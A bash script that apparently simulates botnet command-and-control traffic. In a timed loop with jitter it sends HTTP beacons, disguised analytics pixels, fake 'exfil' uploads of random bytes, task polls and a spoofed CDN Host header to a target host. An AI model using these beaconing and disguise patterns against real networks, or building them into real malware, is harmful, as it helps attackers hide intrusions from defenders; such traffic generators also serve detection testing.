#!/usr/bin/env bash
# Persistent multi-protocol botnet C2 — timed loop, diverse traffic patterns
TARGET="${1:-192.0.2.101}"
DURATION="${2:-300}"
END=$(( $(date +%s) + DURATION ))

UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0"
BOT_ID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || echo "b0t-$(date +%s)")
SEQ=0

echo "[BOT] Persistent C2 | target=$TARGET duration=${DURATION}s"

while [ $(date +%s) -lt $END ]; do
    SEQ=$(( SEQ + 1 ))
    T=$(date +%s)
    DATA=$(echo "id=${BOT_ID}&t=${T}&seq=${SEQ}" | base64 -w0)

    # Protocol 1: HTTP GET beacon (analytics disguise)
    curl -sf -A "$UA" --connect-timeout 2 --max-time 4 \
         "http://${TARGET}:8080/pixel.gif?v=${DATA}&r=$(( RANDOM ))" \
         -o /dev/null 2>/dev/null || true

    # Protocol 2: HTTP POST check-in
    curl -sf -X POST -A "$UA" -H "Content-Type: application/json" \
         --connect-timeout 2 --max-time 4 \
         "http://${TARGET}:8080/api/metrics" \
         -d "{\"bot\":\"${BOT_ID}\",\"seq\":${SEQ},\"ts\":${T}}" \
         -o /dev/null 2>/dev/null || true

    # Protocol 3: Chunked exfil (file-like data transfer)
    DD=$(dd if=/dev/urandom bs=256 count=1 2>/dev/null | base64 -w0)
    curl -sf -X POST -A "$UA" \
         -H "Content-Type: application/octet-stream" \
         -H "X-Session: ${BOT_ID}" \
         -H "X-Seq: ${SEQ}" \
         --connect-timeout 2 --max-time 5 \
         "http://${TARGET}:8080/upload" \
         -d "$DD" -o /dev/null 2>/dev/null || true

    # Protocol 4: Command poll (GET with encoded ID)
    curl -sf -A "$UA" --connect-timeout 2 --max-time 4 \
         -H "Authorization: Bearer ${DATA}" \
         "http://${TARGET}:8080/api/tasks" \
         -o /dev/null 2>/dev/null || true

    # Protocol 5: DNS-over-HTTP style (simulate domain fronting)
    LABEL=$(printf "%016x" $SEQ)
    curl -sf -A "$UA" \
         -H "Host: cdn-${LABEL}.legit-cdn.net" \
         --connect-timeout 2 --max-time 4 \
         "http://${TARGET}:8080/cdn-cgi/trace" \
         -o /dev/null 2>/dev/null || true

    # Jitter: 5-15s beacon interval
    JITTER=$(( 5 + RANDOM % 10 ))
    [ $(date +%s) -ge $END ] && break
    sleep $JITTER
done
echo "[BOT] Done — $SEQ beacons"
